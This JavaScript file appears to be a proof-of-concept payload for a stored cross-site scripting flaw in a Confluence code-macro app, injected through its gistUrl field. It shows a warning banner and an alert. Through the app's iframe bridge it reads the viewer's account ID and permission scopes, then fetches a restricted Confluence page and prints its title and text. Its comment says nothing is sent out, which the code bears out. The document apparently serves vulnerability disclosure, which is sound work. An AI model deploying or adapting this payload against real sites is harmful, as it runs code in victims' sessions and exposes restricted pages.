/* H-01 P2 visual PoC: stored XSS in Better Code Macro (`gistUrl`).
   Benign: renders a visible banner + the viewer's identity + one read-only
   product GET on the restricted page. No writes, no exfiltration. */
(function () {
  var host = document.getElementById('gist-container') || document.body;
  host.innerHTML = '';

  var bar = document.createElement('div');
  bar.style.position = 'fixed';
  bar.style.left = '0';
  bar.style.right = '0';
  bar.style.top = '0';
  bar.style.zIndex = '2147483647';
  bar.style.background = '#d0021b';
  bar.style.color = '#fff';
  bar.style.font = 'bold 22px/1.4 monospace';
  bar.style.padding = '14px 18px';
  bar.style.boxShadow = '0 4px 18px rgba(0,0,0,.5)';
  bar.textContent = 'STORED XSS EXECUTED - arbitrary JavaScript in the app iframe';
  document.body.appendChild(bar);

  var box = document.createElement('div');
  box.style.marginTop = '70px';
  box.style.font = '14px/1.5 monospace';
  box.style.background = '#111';
  box.style.color = '#0f0';
  box.style.padding = '12px';
  box.style.border = '2px solid #0f0';
  document.body.appendChild(box);

  function line(k, v) {
    var d = document.createElement('div');
    d.textContent = k + ': ' + v;
    box.appendChild(d);
  }

  function big(msg) {
    var h = document.createElement('div');
    h.style.font = 'bold 30px/1.3 monospace';
    h.style.color = '#ff0';
    h.textContent = msg;
    box.appendChild(h);
  }

  line('script', 'alarm.js loaded from the stored gistUrl');
  line('document.domain', document.domain);
  line('location.href', location.href.slice(0, 120));

  try { alert('STORED XSS - ' + document.domain); line('alert()', 'shown'); }
  catch (e) { line('alert()', 'blocked: ' + String(e).slice(0, 80)); }

  var bridge = window.__bridge;
  if (!bridge || typeof bridge.callBridge !== 'function') {
    line('bridge', 'missing');
    return;
  }

  bridge.callBridge('getContext').then(function (ctx) {
    big('Executed as ' + ctx.accountId);
    line('app.scopes', ((ctx.permissions && ctx.permissions.scopes) || []).join(','));
    return bridge.callBridge('fetchProduct', {
      product: 'confluence',
      restPath: '/wiki/api/v2/pages/918067?body-format=view',
      fetchRequestInit: { method: 'GET', headers: [['Accept', 'application/json']] }
    });
  }).then(function (r) {
    big('restricted page GET: ' + r.status);
    var title = '(none)', snippet = '';
    try {
      var j = JSON.parse(r.body);
      title = j.title || '(no title)';
      var html = (j.body && j.body.view && j.body.view.value) || '';
      snippet = html.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').trim().slice(0, 160);
    } catch (e) {}
    line('page title', title);
    if (snippet) line('page text', snippet);
  }).catch(function (e) {
    line('error', String(e).slice(0, 200));
  });
})();
